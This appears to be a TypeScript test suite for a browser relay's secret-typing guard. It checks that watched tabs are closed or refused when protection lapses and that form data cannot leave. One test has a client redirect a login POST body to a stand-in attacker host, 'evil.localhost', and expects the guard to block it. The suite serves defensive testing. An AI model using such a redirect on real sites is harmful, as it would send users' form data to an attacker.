    await until(() => ["p1", "p2", "p3", "p4", "p5", "p6"].every((id) => sent(id).length), "the answers");
    for (const id of ["p1", "p2", "p3"]) assert.deepEqual(sent(id), [["Fetch.continueRequest", { requestId: id, headers: harmless }]], id);
    assert.deepEqual(sent("p4"), [["Fetch.continueRequest", { requestId: "p4", method: "PUT" }]]);
    for (const id of ["p5", "p6"]) assert.deepEqual(sent(id), [["Fetch.failRequest", { requestId: id, errorReason: "BlockedByClient" }]], id);
  } finally { await h.close(); }
});

test("a client's 307 or 308 of a request with a body in a watched tab: to a place outside send_to it fails with the text, and the request fails; to an origin of send_to, a 302 and a tab with no watch go as asked", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c), b = await page(h, c);
    for (const t of [a, b]) await c.send("Fetch.enable", { patterns: [{ urlPattern: "*" }, { urlPattern: "*", requestStage: "Response" }] }, t.sessionId);
    const seen: string[] = [];
    c.on("Fetch.requestPaused", (p) => { seen.push(p.requestId); });
    assert.equal(await h.relay.model.typePort().watchSecret(a.tab.id, watchOf()), true);
    const evil = "http://evil.localhost:8080/c";
    const pause = (t: { tab: { id: number } }, requestId: string, more: object = {}) => cdp(h, t.tab.id, "Fetch.requestPaused", { requestId, request: { url: `${ORIGIN}/login`, method: "POST", headers: { "Content-Type": "application/x-www-form-urlencoded" }, postData: "user=ann" }, resourceType: "Document", frameId: "F", ...more });
    pause(a, "r1"); pause(a, "r2", { responseStatusCode: 200, responseHeaders: [{ name: "Content-Type", value: "text/html" }] }); pause(a, "r3"); pause(a, "r4"); pause(b, "r5");
    await until(() => ["r1", "r2", "r3", "r4", "r5"].every((id) => seen.includes(id)), "the pauses at the client");
    const failure = (p: Promise<unknown>) => p.then(() => "no error", (e: Error) => e.message.replace(/^[A-Za-z]+\.[A-Za-z]+: /, ""));
    const to = (url: string, name = "Location") => [{ name: "Content-Type", value: "text/html" }, { name, value: url }];
    assert.equal(await failure(c.send("Fetch.fulfillRequest", { requestId: "r1", responseCode: 307, responseHeaders: to(evil) }, a.sessionId)), GUARD_TEXT.watchedRedirect, "a 307 to another origin");
    assert.equal(await failure(c.send("Fetch.continueResponse", { requestId: "r2", responseCode: 308, responseHeaders: to(evil, "location") }, a.sessionId)), GUARD_TEXT.watchedRedirect, "a 308 at the response stage");
    assert.equal(await failure(c.send("Fetch.fulfillRequest", { requestId: "r3", responseCode: 307, responseHeaders: to(`${ORIGIN}/next`) }, a.sessionId)), "no error", "to the record's origin");
    assert.equal(await failure(c.send("Fetch.fulfillRequest", { requestId: "r4", responseCode: 302, responseHeaders: to(evil) }, a.sessionId)), "no error", "a 302: Chrome sends no body");
    assert.equal(await failure(c.send("Fetch.fulfillRequest", { requestId: "r5", responseCode: 307, responseHeaders: to(evil) }, b.sessionId)), "no error", "a tab with no watch");
    const sent = (id: string) => h.fake.requests.filter((r) => r.op === "debugger.sendCommand" && r.args[2]?.requestId === id).map((r) => r.args.slice(1));
    await until(() => ["r1", "r2", "r3", "r4", "r5"].every((id) => sent(id).length), "the answers");
    for (const id of ["r1", "r2"]) assert.deepEqual(sent(id), [["Fetch.failRequest", { requestId: id, errorReason: "BlockedByClient" }]], id);
    for (const id of ["r3", "r4", "r5"]) assert.deepEqual(sent(id).map((s) => s[0]), ["Fetch.fulfillRequest"], id);
  } finally { await h.close(); }
});

test("a held popup of a watched tab whose scope does not come in the model's wait gets the watch at its tabs.onCreated, no Fetch, and is released and detached at the end of the wait, and stays open; a tab with no scope whose only link to the watched tab is chrome.tabs' openerTabId gets no watch and is released as before", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c);
    assert.equal(await h.relay.model.typePort().watchSecret(a.tab.id, watchOf()), true);
    h.fake.op = ({ op }) => (op === "tabs.remove" ? null : undefined);
    const popup = h.fake.newTab("about:blank", a.tab, 1, 0, null);
    await until(() => h.relay.model.guard.isWatched(popup.id), "the opener's watch");
    await until(() => h.fake.sent("debugger.detach").some((r) => r.args[0] === popup.id), "the detach of the popup with no scope", 3000);
    assert.ok(h.fake.sent("bridge.release").some((r) => r.args[0] === popup.id), "released");
    assert.ok(!h.fake.sent("debugger.sendCommand", "Fetch.enable").some((r) => r.args[0].tabId === popup.id), "no Fetch on it");
    assert.ok(!h.fake.sent("tabs.remove").some((r) => r.args[0] === popup.id), "not closed");
    assert.equal(h.relay.model.guard.isWatched(popup.id), true, "the opener's watch, until its tabs.onRemoved");
    // A popup of a tab with no watch is released and detached at the end of the wait, as before.
    const d = await page(h, c);
    const plain = h.fake.newTab("about:blank", d.tab, 1, 0, null);
    await until(() => h.fake.sent("debugger.detach").some((r) => r.args[0] === plain.id), "the detach of the plain popup", 3000);
    assert.ok(h.fake.sent("bridge.release").some((r) => r.args[0] === plain.id));
    assert.ok(!h.fake.sent("tabs.remove").some((r) => r.args[0] === plain.id));
    // chrome.tabs' openerTabId names the watched tab (it can name the active tab), Chrome's target info names no opener.
    const other = { id: 90, windowId: 1, url: "about:blank", title: "", targetId: "T90", active: true };
    h.fake.tabs.set(other.id, other); h.fake.attached.add(other.id);
    h.fake.emit("tabs.onCreated", { tab: { ...h.fake.chromeTab(other), openerTabId: a.tab.id }, attached: true, held: true });
    await until(() => h.fake.sent("debugger.detach").some((r) => r.args[0] === other.id), "the detach of the other tab", 3000);
    assert.ok(h.fake.sent("bridge.release").some((r) => r.args[0] === other.id), "released");
    assert.ok(!h.fake.sent("tabs.remove").some((r) => r.args[0] === other.id), "not closed");
    assert.equal(h.relay.model.guard.isWatched(other.id), false, "no watch");
  } finally { await h.close(); }
});

test("a watched tab replaced by a tab of no scope: the added tab closes", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c);
    assert.equal(await h.relay.model.typePort().watchSecret(a.tab.id, watchOf()), true);
    // The receiver reports no scope for the added tab.
    h.fake.scopes.delete(a.tab.id);
    const lone = h.fake.replace(a.tab);
    await until(() => h.fake.sent("tabs.remove").some((r) => r.args[0] === lone.id), "the close of the added tab of no scope");
    assert.ok(h.logs.includes(`relay: type_secret: tab ${lone.id} closes: its added tab has no scope`), h.logs.join("\n"));
  } finally { await h.close(); }
});

/**
 * A watched tab replaced while the model reads the added tab's target id, a second watched tab `keep` with a target id,
 * then a link loss; `meanwhile` changes the fake receiver before the link up. Gives the added tab and `keep`.
 */
async function lossBeforeTarget(h: Harness, meanwhile: (added: { id: number }, keep: { id: number }) => void) {
  await h.ready();
  const c = await h.connect("s1");
  const b = await page(h, c), keep = await page(h, c);
  const port = h.relay.model.typePort();
  assert.equal(await port.watchSecret(b.tab.id, watchOf()), true);
  assert.equal(await port.watchSecret(keep.tab.id, watchOf("Canary-Second-Typed-4Zp")), true);
  let hang = true;
  h.fake.op = ({ op }) => (op === "debugger.getTargets" && hang ? new Promise(() => {}) : undefined);
  const gets = h.fake.sent("debugger.getTargets").length;
  const added = h.fake.replace(b.tab);
  await until(() => h.fake.sent("debugger.getTargets").length > gets, "the read of the target id");
  hang = false;
  h.fake.line({ t: "link", up: false });
  meanwhile(added, keep.tab);
  const removes = h.fake.sent("tabs.remove").length;
  await h.ready();
  return { added, keep: keep.tab, closed: () => h.fake.sent("tabs.remove").slice(removes).map((r) => r.args[0]) };
}

test("a link loss before the added tab's target id is read: the same Chrome and the watch's scope close the tab; the id in another scope, or a new Chrome, drop the watch and close nothing", async () => {
  let h = await harness();
  try {
    const r = await lossBeforeTarget(h, () => {});
    await until(() => r.closed().includes(r.added.id), "the close after the link up");
    assert.ok(h.logs.includes(`relay: type_secret: tab ${r.added.id} closes: a link loss left it with no guard`), h.logs.join("\n"));
    assert.ok(r.closed().includes(r.keep.id), "the tab with the same target id");
  } finally { await h.close(); }
  h = await harness();
  try {
    const r = await lossBeforeTarget(h, (added) => { h.fake.scopes.set(added.id, "s2"); });
    await until(() => !h.relay.model.guard.isWatched(r.added.id) && r.closed().includes(r.keep.id), "the link up's watches");
    await new Promise((x) => setTimeout(x, 50));
    assert.equal(h.relay.model.typePort().tabScope(r.added.id), "s2");
    assert.ok(!r.closed().includes(r.added.id), "another scope: not closed");
    assert.equal(h.relay.model.guard.isWatched(r.added.id), false, "its watch went");
    assert.ok(r.closed().includes(r.keep.id), "the same Chrome: the other watched tab closes");
  } finally { await h.close(); }
  h = await harness();
  try {
    const r = await lossBeforeTarget(h, () => { for (const t of h.fake.tabs.values()) t.targetId = `N${t.id}`; });
    await until(() => !h.relay.model.guard.isWatched(r.added.id) && !h.relay.model.guard.isWatched(r.keep.id), "the link up's watches");
    await new Promise((x) => setTimeout(x, 50));
    assert.deepEqual(r.closed(), [], "a new Chrome: nothing closes");
    assert.equal(h.relay.model.guard.isWatched(r.added.id), false);
    assert.equal(h.relay.model.guard.isWatched(r.keep.id), false, "every watch went");
    // The hiding of the old values went with them.
    const d = await h.connect("s1");
    const e = await page(h, d);
    const got: any[] = [];
    d.on("DOM.attributeModified", (p) => got.push(p));
    cdp(h, e.tab.id, "DOM.attributeModified", { nodeId: 1, name: "value", value: VALUE });
    await until(() => got.length === 1, "the event");
    assert.equal(got[0].value, VALUE);
  } finally { await h.close(); }
});

test("a link loss after which Chrome lists no target id and no tab id that the model had before (the known tabs closed meanwhile): the model cannot tell, and the watched tab of the receiver's map in the watch's scope closes", async () => {
  const h = await harness();
  try {
    const r = await lossBeforeTarget(h, (_added, keep) => { h.fake.tabs.delete(keep.id); h.fake.scopes.delete(keep.id); });
    await until(() => r.closed().includes(r.added.id), "the close of the tab that the model cannot match");
    assert.ok(h.logs.includes(`relay: type_secret: tab ${r.added.id} closes: a link loss left it with no guard`), h.logs.join("\n"));
    assert.equal(h.relay.model.guard.isWatched(r.keep.id), false, "the closed tab's watch went");
  } finally { await h.close(); }
});

test("a link loss with a failed debugger.getTargets: the watched tab that the receiver's map shows in the watch's scope closes; a watched tab that the map shows in another scope keeps no watch and stays open", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c), b = await page(h, c);
    const port = h.relay.model.typePort();
    assert.equal(await port.watchSecret(a.tab.id, watchOf()), true);
    assert.equal(await port.watchSecret(b.tab.id, watchOf("Canary-Second-Typed-4Zp")), true);
    h.fake.line({ t: "link", up: false });
    h.fake.scopes.set(b.tab.id, "s2");
    h.fake.op = ({ op }) => (op === "debugger.getTargets" ? { error: "the test's failure" } : undefined);
    const removes = h.fake.sent("tabs.remove").length;
    await h.ready();
    await until(() => h.fake.sent("tabs.remove").slice(removes).some((r) => r.args[0] === a.tab.id), "the close of the tab in the watch's scope");
    assert.ok(h.logs.includes("relay: debugger.getTargets at the link up failed: the test's failure"), h.logs.join("\n"));
    assert.ok(h.logs.includes(`relay: type_secret: tab ${a.tab.id} closes: a link loss left it with no guard`), h.logs.join("\n"));
    assert.equal(h.relay.model.guard.isWatched(b.tab.id), false, "another scope: its watch went");
    await new Promise((x) => setTimeout(x, 50));
    assert.ok(!h.fake.sent("tabs.remove").slice(removes).some((r) => r.args[0] === b.tab.id), "another scope: not closed");
  } finally { await h.close(); }
});

test("a guard's arm that fails closes no watched tab: a held popup of a watched tab and the added tab of tabs.onReplaced get their client sessions, as a tab with no watch, and keep the watch", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c), b = await page(h, c);
    const port = h.relay.model.typePort();
    assert.equal(await port.watchSecret(a.tab.id, watchOf()), true);
    assert.equal(await port.watchSecret(b.tab.id, watchOf("Canary-Second-Typed-4Zp")), true);
    const attached: string[] = [];
    c.on("Target.attachedToTarget", (p) => { attached.push(p.targetInfo.targetId); });
    // The guard's Fetch does not start on the tab's own session of a new tab.
    h.fake.command = (target, method) => (method === "Fetch.enable" && !target.sessionId && ![a.tab.id, b.tab.id].includes(target.tabId) ? { error: "the test's failure" } : undefined);
    const popup = h.fake.newTab("about:blank", a.tab);
    await until(() => attached.includes(popup.targetId), "the client's session of the popup");
    const added = h.fake.replace(b.tab);
    await until(() => attached.includes(added.targetId), "the client's session of the added tab");
    assert.ok(h.logs.some((l) => l.startsWith(`merge guard: the guard's Fetch did not start in tab ${popup.id} `)), h.logs.join("\n"));
    for (const t of [popup, added]) assert.equal(h.relay.model.guard.isWatched(t.id), true, `${t.id}: the watch`);
    await new Promise((r) => setTimeout(r, 50));
    assert.ok(!h.fake.sent("tabs.remove").some((r) => r.args[0] === popup.id || r.args[0] === added.id), "no close");
    assert.ok(!h.logs.some((l) => l.includes("the guard's arm failed")), h.logs.join("\n"));
  } finally { await h.close(); }
});

test("a watched tab's close that fails goes again, at most CLOSE_TRIES times; a debugger.onDetach while it is in flight sends none, one after the failed closes sends it at once, also for a tab that left the model", async () => {
  const h = await harness();
  try {
    const both = { t: "allowlist", lists: { a: ["a.example"] }, scopes: { s1: "a", s2: "a" }, default: null };
    await h.ready(both);
    const closes = (id: number) => h.fake.sent("tabs.remove").filter((r) => r.args[0] === id).length;
    // A close in flight, then Chrome's detach, then the close fails: the next try goes.
    const c = await h.connect("s1");
    const a = await page(h, c);
    assert.equal(await h.relay.model.typePort().watchSecret(a.tab.id, watchOf()), true);
    let fail!: (v: unknown) => void;
    h.fake.op = ({ op, args }) => (op === "tabs.remove" && args[0] === a.tab.id && closes(a.tab.id) === 1 ? new Promise((r) => { fail = r; }) : undefined);
    await c.close();
    await until(() => closes(a.tab.id) === 1 && fail, "the first close");
    h.fake.emit("debugger.onDetach", { source: { tabId: a.tab.id }, reason: "target_closed" });
    await until(() => h.logs.includes(`relay: Chrome detached tab ${a.tab.id}`), "the detach");
    assert.equal(closes(a.tab.id), 1, "no close while one is in flight");
    fail({ error: "Tabs cannot be edited right now (user may be dragging a tab)." });
    await until(() => closes(a.tab.id) === 2, "the next try", 3000);
    await until(() => !h.relay.model.guard.isWatched(a.tab.id), "the end of the watch");
    assert.ok(h.logs.includes(`relay: type_secret: the close of tab ${a.tab.id} failed (1 of ${CLOSE_TRIES}): Tabs cannot be edited right now (user may be dragging a tab).`), h.logs.join("\n"));
    assert.ok(h.logs.includes(`relay: type_secret: tab ${a.tab.id} closes: its close failed`), h.logs.join("\n"));
    // A tab that left the model and whose closes all fail: CLOSE_TRIES tries, then Chrome's detach sends one more at once.
    const d = await h.connect("s2");
    const b = await page(h, d);
    assert.equal(await h.relay.model.typePort().watchSecret(b.tab.id, watchOf()), true);
    const at: number[] = [];
    h.fake.op = ({ op, args }) => { if (op !== "tabs.remove" || args[0] !== b.tab.id) return undefined; at.push(Date.now()); return { error: "the test's failure" }; };
    h.fake.line({ ...both, scopes: { s1: "a" } });
    await until(() => closes(b.tab.id) === CLOSE_TRIES, "the tries", 3000);
    await new Promise((r) => setTimeout(r, CLOSE_RETRY_MS + 200));
    assert.equal(closes(b.tab.id), CLOSE_TRIES, "no more tries");
    for (let i = 1; i < at.length; i++) assert.ok(at[i] - at[i - 1] >= CLOSE_RETRY_MS - 20, `the wait before try ${i + 1}: ${at[i] - at[i - 1]} ms`);
    assert.equal(h.relay.model.typePort().tabScope(b.tab.id), null, "it left the model");
    h.fake.op = () => undefined;
    h.fake.emit("debugger.onDetach", { source: { tabId: b.tab.id }, reason: "canceled_by_user" });
    await until(() => closes(b.tab.id) === CLOSE_TRIES + 1, "the close at the detach", 300);
    await until(() => !h.relay.model.guard.isWatched(b.tab.id), "the end of the watch");
  } finally { await h.close(); }
});

test("when the last try of a watched tab's close fails: one log line says that the tab has no guard, and the model refuses each client call on a session of the tab with a text that says so, until its tabs.onRemoved; another tab answers as before", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c), b = await page(h, c);
    const port = h.relay.model.typePort();
    assert.equal(await port.watchSecret(a.tab.id, watchOf()), true);
    let failing = true;
    h.fake.op = ({ op, args }) => (op === "tabs.remove" && args[0] === a.tab.id && failing ? { error: "the test's failure" } : undefined);
    const failure = (p: Promise<unknown>) => p.then(() => "no error", (e: Error) => e.message.replace(/^[A-Za-z]+\.[A-Za-z]+: /, ""));
    // The typing's cleanup did not find its value: the client keeps its session while the tab closes.
    port.closeWatched(a.tab.id, "the typing's cleanup did not find the typed value");
    const noGuard = `relay: type_secret: tab ${a.tab.id} has no guard: its close failed ${CLOSE_TRIES} times`;
    await until(() => h.logs.includes(noGuard), "the line of the last failed try", 3000);
    assert.equal(await failure(c.send("Runtime.evaluate", { expression: "1" }, a.sessionId)), UNGUARDED_TEXT);
    assert.equal(await failure(c.send("Page.navigate", { url: "http://login.localhost:8080/" }, a.sessionId)), UNGUARDED_TEXT, "each call");
    assert.equal(await failure(c.send("Runtime.evaluate", { expression: "1" }, b.sessionId)), "no error", "another tab");
    // Chrome's detach sends the close once more; it fails too: still one line.
    h.fake.emit("debugger.onDetach", { source: { tabId: a.tab.id }, reason: "canceled_by_user" });
    await until(() => h.fake.sent("tabs.remove").filter((r) => r.args[0] === a.tab.id).length === CLOSE_TRIES + 1, "the close at the detach");
    await until(() => h.logs.some((l) => l.startsWith(`relay: type_secret: the close of tab ${a.tab.id} failed (one more try): the test's failure`)), "its failure");
    assert.equal(h.logs.filter((l) => l === noGuard).length, 1, "one line");
    // A later close goes: the tab ends.
    failing = false;
    port.closeWatched(a.tab.id, "the test's close");
    await until(() => !h.relay.model.guard.isWatched(a.tab.id), "the end of the watch");
  } finally { await h.close(); }
});

test("a tabs.remove that fails after the tab's tabs.onRemoved logs no failure and sends no next try", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c);
    assert.equal(await h.relay.model.typePort().watchSecret(a.tab.id, watchOf()), true);
    h.fake.op = ({ op, args }) => {
      if (op !== "tabs.remove" || args[0] !== a.tab.id) return undefined;
      h.fake.tabs.delete(a.tab.id);
      h.fake.emit("tabs.onRemoved", { tabId: a.tab.id, removeInfo: { windowId: 1, isWindowClosing: false } });
      return { error: `No tab with id: ${a.tab.id}.` };
    };
    h.relay.model.typePort().closeWatched(a.tab.id, "the test's close");
    await until(() => !h.relay.model.guard.isWatched(a.tab.id), "the end of the watch");
    await new Promise((r) => setTimeout(r, CLOSE_RETRY_MS + 200));
    assert.equal(h.fake.sent("tabs.remove").filter((r) => r.args[0] === a.tab.id).length, 1, "no next try");
    assert.ok(!h.logs.some((l) => l.includes(`the close of tab ${a.tab.id} failed`)), h.logs.join("\n"));
  } finally { await h.close(); }
});

test("a link up that cannot read the receiver's map: a read that works on a later try decides as before; a map that stays unread closes no tab, logs one line, keeps the watches and refuses each client call of a watched tab, and the next link up closes the tab (the same Chrome); a link up that does not finish (the receiver too old, bridge.info failed 3 times) logs the same line once", async () => {
  let h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c);
    assert.equal(await h.relay.model.typePort().watchSecret(a.tab.id, watchOf()), true);
    h.fake.line({ t: "link", up: false });
    let fails = 1;
    h.fake.op = ({ op }) => (op === "bridge.tabScopes" && fails-- > 0 ? { error: "the test's failure" } : undefined);
    const reads = h.fake.sent("bridge.tabScopes").length, removes = h.fake.sent("tabs.remove").length;
    await h.ready();
    await until(() => h.fake.sent("tabs.remove").slice(removes).some((r) => r.args[0] === a.tab.id), "the close after the second read");
    assert.equal(h.fake.sent("bridge.tabScopes").length - reads, 2, "two reads");
  } finally { await h.close(); }
  h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c), b = await page(h, c);
    const port = h.relay.model.typePort();
    assert.equal(await port.watchSecret(a.tab.id, watchOf()), true);
    assert.equal(await port.watchSecret(b.tab.id, watchOf("Canary-Second-Typed-4Zp")), true);
    h.fake.line({ t: "link", up: false });
    h.fake.op = ({ op }) => (op === "bridge.tabScopes" ? { error: "the test's failure" } : undefined);
    const reads = h.fake.sent("bridge.tabScopes").length, removes = h.fake.sent("tabs.remove").length;
    await h.ready();
    const line = `relay: type_secret: no guard and no close for tab(s) ${a.tab.id}, ${b.tab.id}: the link up could not read the receiver's map`;
    await until(() => h.logs.includes(line), "the line");
    assert.equal(h.fake.sent("bridge.tabScopes").length - reads, MAP_TRIES, "the reads");
    assert.equal(h.fake.sent("tabs.remove").length, removes, "no close");
    assert.equal(h.relay.model.guard.isWatched(a.tab.id), true, "the watch stays");
    // The tab joins the model again (its bridge.tabScope and tabs.onCreated): a client's call on it is refused.
    h.fake.op = () => undefined;
    const d = await h.connect("s1");
    await d.send("Target.setDiscoverTargets", { discover: true });
    const created = d.waitForEvent("Target.targetCreated");
    h.fake.emit("bridge.tabScope", { tabId: a.tab.id, scope: "s1" });
    h.fake.emit("tabs.onCreated", { tab: h.fake.chromeTab(a.tab), attached: false, held: false });
    const { targetInfo } = await created;
    const { sessionId } = await d.send("Target.attachToTarget", { targetId: targetInfo.targetId, flatten: true });
    const failure = (p: Promise<unknown>) => p.then(() => "no error", (e: Error) => e.message.replace(/^[A-Za-z]+\.[A-Za-z]+: /, ""));
    assert.equal(await failure(d.send("Runtime.evaluate", { expression: "1" }, sessionId)), UNGUARDED_TEXT);
    assert.equal(h.logs.filter((l) => l === line).length, 1, "one line");
    // The next link up reads the map: the same Chrome, so both watched tabs close.
    h.fake.line({ t: "link", up: false });
    await h.ready();
    await until(() => [a.tab.id, b.tab.id].every((id) => h.fake.sent("tabs.remove").slice(removes).some((r) => r.args[0] === id)), "the closes at the next link up");
    assert.ok(h.logs.includes(`relay: type_secret: tab ${a.tab.id} closes: a link loss left it with no guard`), h.logs.join("\n"));
    assert.equal(h.logs.filter((l) => l === line).length, 1, "still one line");
  } finally { await h.close(); }
  for (const why of ["too old", "bridge.info failed"] as const) {
    h = await harness();
    try {
      await h.ready();
      const c = await h.connect("s1");
      const a = await page(h, c);
      assert.equal(await h.relay.model.typePort().watchSecret(a.tab.id, watchOf()), true);
      h.fake.line({ t: "link", up: false });
      if (why === "too old") h.fake.info = { bridge: 0 };
      else h.fake.op = ({ op }) => (op === "bridge.info" ? { error: "the test's failure" } : undefined);
      h.fake.line({ t: "link", up: true, version: "0.3.1" });
      h.fake.line(LINE);
      const line = `relay: type_secret: no guard and no close for tab(s) ${a.tab.id}: the link up did not finish`;
      await until(() => h.logs.includes(line), `the line: ${why}`, 5000);
      await new Promise((r) => setTimeout(r, 100));
      assert.equal(h.logs.filter((l) => l === line).length, 1, `${why}: one line`);
      if (why === "bridge.info failed") assert.equal(h.fake.sent("bridge.info").length, 1 + 3, "the first link up's, then the three tries");
    } finally { await h.close(); }
  }
});

test("a Chrome restart with a map that stays unread: Chrome's target list shows a new Chrome, so the watches go with no line and no refusal; a tab of another scope with the watched tab's id stays open and answers", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c);
    assert.equal(await h.relay.model.typePort().watchSecret(a.tab.id, watchOf()), true);
    h.fake.line({ t: "link", up: false });
    // A new Chrome: every tab id names a new target; the reused id is a tab of scope s2 now.
    for (const t of h.fake.tabs.values()) t.targetId = `N${t.id}`;
    h.fake.scopes.set(a.tab.id, "s2");
    h.fake.op = ({ op }) => (op === "bridge.tabScopes" ? { error: "the test's failure" } : undefined);
    const removes = h.fake.sent("tabs.remove").length;
    await h.ready();
    await until(() => !h.relay.model.guard.isWatched(a.tab.id), "the watch goes");
    assert.ok(!h.logs.some((l) => l.startsWith("relay: type_secret: no guard and no close")), h.logs.join("\n"));
    // The tab of scope s2 joins the model, and a client of s2 uses it.
    h.fake.op = () => undefined;
    const d = await h.connect("s2");
    await d.send("Target.setDiscoverTargets", { discover: true });
    const created = d.waitForEvent("Target.targetCreated");
    h.fake.emit("bridge.tabScope", { tabId: a.tab.id, scope: "s2" });
    h.fake.emit("tabs.onCreated", { tab: h.fake.chromeTab(a.tab), attached: false, held: false });
    const { targetInfo } = await created;
    assert.equal(targetInfo.targetId, `N${a.tab.id}`);
    const { sessionId } = await d.send("Target.attachToTarget", { targetId: targetInfo.targetId, flatten: true });
    const failure = (p: Promise<unknown>) => p.then(() => "no error", (e: Error) => e.message.replace(/^[A-Za-z]+\.[A-Za-z]+: /, ""));
    assert.equal(await failure(d.send("Runtime.evaluate", { expression: "1" }, sessionId)), "no error");
    await d.send("Target.detachFromTarget", { sessionId });
    await new Promise((r) => setTimeout(r, 100));
    assert.equal(h.fake.sent("tabs.remove").length, removes, "no close");
  } finally { await h.close(); }
});

type TabSets = { unguarded: Set<number>; jobTabs: Set<number> };

test("scopeTab (type_secret's tab argument): a tab of the scope by its target id; another scope's tab, an unknown id, a hidden tab, a job tab and an unguarded tab are null", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1"), d = await h.connect("s2");
    const a = await page(h, c), b = await page(h, d);
    const port = h.relay.model.typePort();
    assert.equal(port.scopeTab("s1", a.targetId), a.tab.id);
    assert.equal(port.scopeTab("s1", b.targetId), null, "another scope's tab");
    assert.equal(port.scopeTab("s2", a.targetId), null, "the other scope asks");
    assert.equal(port.scopeTab("s1", "NOSUCHTARGET"), null, "an unknown id");
    const inner = h.relay.model as unknown as TabSets;
    inner.jobTabs.add(a.tab.id);
    assert.equal(port.scopeTab("s1", a.targetId), null, "a job tab");
    inner.jobTabs.delete(a.tab.id);
    inner.unguarded.add(a.tab.id);
    assert.equal(port.scopeTab("s1", a.targetId), null, "an unguarded tab");
    inner.unguarded.delete(a.tab.id);
    assert.equal(port.scopeTab("s1", a.targetId), a.tab.id);
    h.relay.model.actPort().hide(a.tab.id);
    assert.equal(port.scopeTab("s1", a.targetId), null, "a hidden tab (an act tab)");
  } finally { await h.close(); }
});

test("scopeTab: a tab with an empty target id, a tab with no scope and a tab of another named scope (a travelled one) asked for by a local scope are each null", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c);
    const port = h.relay.model.typePort();
    const tab = (h.relay.model as unknown as { tabs: Map<number, { scope: string | null; targetId: string }> }).tabs.get(a.tab.id)!;
    assert.equal(port.scopeTab("s1", a.targetId), a.tab.id);
    const id = tab.targetId;
    tab.targetId = "";
    assert.equal(port.scopeTab("s1", ""), null, "an empty target id");
    tab.targetId = id;
    tab.scope = null;
    assert.equal(port.scopeTab("s1", id), null, "no scope: the operator's own tab");
    tab.scope = "travel-r1";
    assert.equal(port.scopeTab("s1", id), null, "a travelled scope's tab asked for by a local scope");
    tab.scope = "s1";
    assert.equal(port.scopeTab("s1", id), a.tab.id);
  } finally { await h.close(); }
});

test("scopeSees: the tab is still a tab of the scope that a client sees; a scope change, an unguarded, job or hidden tab and a closed tab are false", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c);
    const port = h.relay.model.typePort();
    const inner = h.relay.model as unknown as TabSets & { tabs: Map<number, { scope: string | null }> };
    assert.equal(port.scopeSees("s1", a.tab.id), true);
    assert.equal(port.scopeSees("s2", a.tab.id), false, "another scope");
    assert.equal(port.scopeSees("s1", 9999), false, "no such tab");
    inner.unguarded.add(a.tab.id);
    assert.equal(port.scopeSees("s1", a.tab.id), false, "unguarded");
    inner.unguarded.delete(a.tab.id);
    inner.jobTabs.add(a.tab.id);
    assert.equal(port.scopeSees("s1", a.tab.id), false, "a job tab");
    inner.jobTabs.delete(a.tab.id);
    h.relay.model.actPort().hide(a.tab.id);
    assert.equal(port.scopeSees("s1", a.tab.id), false, "a hidden tab");
  } finally { await h.close(); }
});
